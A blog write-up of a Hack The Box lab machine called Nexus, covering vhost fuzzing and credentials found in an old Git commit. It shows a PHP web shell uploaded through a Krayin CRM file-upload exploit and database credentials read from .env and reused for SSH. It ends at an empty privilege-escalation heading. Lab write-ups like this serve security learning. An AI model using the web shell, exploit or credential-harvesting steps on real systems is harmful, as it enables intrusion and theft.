---
title: HTB Labs - Nexus Writeup
excerpt: A simple writeup on solving Nexus box on HTB Labs
date: 2026-08-28
tags:
  - cybersecurity
  - htb-labs
  - challenges
---
It's been so long since I solved HTB boxes.. which is kind of shame, because I'm currently working in cybersecurity and I should keep learning T_T

## Enumeration

```
$ nmap -sV -T4 10.129.234.54
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-28 23:03 -0400
Nmap scan report for 10.129.234.54
Host is up (0.99s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.48 seconds
```

Add the IP address to `/etc/hosts`. Then navigate to `http://10.129.234.54`

![[htb-labs-nexus.png]]

![[htb-labs-nexus-1.png]]

It seems that there are nothing more than just a static page and email address j.matthew@nexus.htb. There must be more. Let's try to fuzz the vhosts.

```
ffuf -u http://nexus.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -H 'HOST: FUZZ.nexus.htb' -fc 302 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://nexus.htb
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.nexus.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 302
________________________________________________

git                     [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 518ms]
:: Progress: [4989/4989] :: Job [1/1] :: 292 req/sec :: Duration: [0:00:24] :: Errors: 0 ::
```

Oh, we found `git.nexus.htb`. Add that to /etc/hosts, and let's check the web.

![[htb-labs-nexus-2.png]]

![[htb-labs-nexus-3.png]]

We found a Gitea default page. This page also shows the version: 1.26.0. Let's explore the repos.

![[htb-labs-nexus-4.png]]

![[htb-labs-nexus-5.png]]

It looks like the admin committed an .env and docker-compose.yml file. Nothing interesting here except the fact there's billing.nexus.htb in .env. Put it in vhosts and we will see the web later. But wait, if we noticed, there are 2 commits in the repository. If this is the latest commit, let's see the previous commit.

![[htb-labs-nexus-6.png]]

Hahah, we found `N27xh!!2ucY04` ! And it seems that this `billing.nexus.htb` has this username and password. Let's navigate to the website... omg the VPN (or just my network) is so slow it's kinda frustating.

![[htb-labs-nexus-7.png]]

Wait, laravel debug? Anyway, the form has email address and password. Let's try the j.matthew@nexus.htb we found earlier in the page, and the password recently in the repo.

![[htb-labs-nexus-8.png]]

The credential works. And if we see click on the profile, we got that this is Krayin 2.2.0. 

![[htb-labs-nexus-9.png]]

## Initial Foothold

There is an arbitrary file upload which leads to RCE (CVE-2026-38526) with exploit available [here](https://www.exploit-db.com/exploits/52629). Paste the code to a file and use it.

```
$ python3 krayin.py --help                                                                          
usage: krayin.py [-h] -t TARGET -u USER -p PASSWORD -f FILE

Exploit for CVE-2026-38526, authenticated file upload.

options:
  -h, --help            show this help message and exit
  -t, --target TARGET   Target url. E.g. http://127.0.0.1
  -u, --user USER       Email.
  -p, --password PASSWORD
                        Password.
  -f, --file FILE       File to upload (/home/user/shell.php).
```

So it is an arbitrary file upload. Let's try to upload a reverse shell and prepare the listener (I use penelope)

```
$ cat shell.php   
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>

$ python3 krayin.py -t http://billing.nexus.htb -u j.matthew@nexus.htb -p 'N27xh!!2ucY04' -f ./shell.php
[+] File uploaded successfully.
Path to file: http://billing.nexus.htb/storage/tinymce/b231661133328150b67ea61e006bda41.php
```

```
$ penelope 4444
```

Then, navigate to `[http://](http://billing.nexus.htb/storage/tinymce/b231661133328150b67ea61e006bda41.php?cmd=<payload>`. The payload is available as ready-to-paste in penelope (so convenient!)

![[Pasted image 20260829133205.png]]

Krayin... let's explore the app from this directory. Explore the home directory too.

```
www-data@nexus:~/krayin$ ls -la
total 568
drwxr-xr-x 14 www-data www-data   4096 May 12 12:06 .
drwxr-xr-x  4 root     root       4096 May 12 12:06 ..
-rw-r--r--  1 www-data www-data    220 Mar 17 09:46 .editorconfig
-rw-r--r--  1 www-data www-data   1195 Apr 22 22:50 .env
-rw-r--r--  1 www-data www-data   1124 Mar 17 09:46 .env.example
-rw-r--r--  1 www-data www-data    186 Mar 17 09:46 .gitattributes
-rw-r--r--  1 www-data www-data    455 Mar 17 09:46 .gitignore
-rw-r--r--  1 www-data www-data   3353 Mar 17 09:46 CODE_OF_CONDUCT.md
-rw-r--r--  1 www-data www-data   1078 Mar 17 09:46 LICENSE
-rw-r--r--  1 www-data www-data   5920 Mar 17 09:46 README.md
-rw-r--r--  1 www-data www-data   1783 Mar 17 09:46 UPGRADE.md
drwxr-xr-x  5 www-data www-data   4096 May 12 12:06 app
-rwxr-xr-x  1 www-data www-data    350 Mar 17 09:46 artisan
drwxr-xr-x  3 www-data www-data   4096 May 12 12:06 bootstrap
-rw-r--r--  1 www-data www-data   3824 Mar 17 09:46 composer.json
-rw-r--r--  1 www-data www-data 454427 Mar 17 09:46 composer.lock
drwxr-xr-x  2 www-data www-data   4096 May 12 12:06 config
drwxr-xr-x  5 www-data www-data   4096 May 12 12:06 database
-rw-r--r--  1 www-data www-data     32 Mar 17 09:46 example.txt
drwxr-xr-x  3 www-data www-data   4096 May 12 12:06 lang
-rw-r--r--  1 www-data www-data    216 Mar 17 09:46 package.json
drwxr-xr-x  3 www-data www-data   4096 May 12 12:06 packages
-rw-r--r--  1 www-data www-data   1164 Mar 17 09:46 phpunit.xml
-rw-r--r--  1 www-data www-data    173 Mar 17 09:46 pint.json
drwxr-xr-x  6 www-data www-data   4096 May 12 12:06 public
drwxr-xr-x  5 www-data www-data   4096 May 12 12:06 resources
drwxr-xr-x  2 www-data www-data   4096 May 12 12:06 routes
drwxrwxr-x  6 www-data www-data   4096 May 12 12:06 storage
drwxr-xr-x  4 www-data www-data   4096 May 12 12:06 tests
drwxr-xr-x 71 www-data www-data   4096 May 12 12:06 vendor
-rw-r--r--  1 www-data www-data    263 Mar 17 09:46 vite.config.js
```

Oh, we found .env file. Let's open it.

```
www-data@nexus:~/krayin$ cat .env
APP_NAME="Krayin CRM"
APP_ENV=local
APP_KEY=base64:n4swv+4YcBtCr1OPHBe69GxK06/X1y1vCQU1SIMIC7Q=
APP_DEBUG=true
APP_URL=http://billing.nexus.htb
APP_TIMEZONE=Asia/Kolkata
APP_LOCALE=en
APP_CURRENCY=USD

VITE_HOST=
VITE_PORT=

LOG_CHANNEL=stack
LOG_LEVEL=debug

DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
...
```


Oh, seems like there's new password different from one we found on the repo commit.

```
www-data@nexus:~/krayin$ ls /home
git  jones
www-data@nexus:~/krayin$ ls /home/jones
ls: cannot open directory '/home/jones': Permission denied
```

There's a user `jones`. Let's try to ssh using our newly found username and password.

![[htb-labs-nexus-12.png]]

It works!

## Privilege Escalation

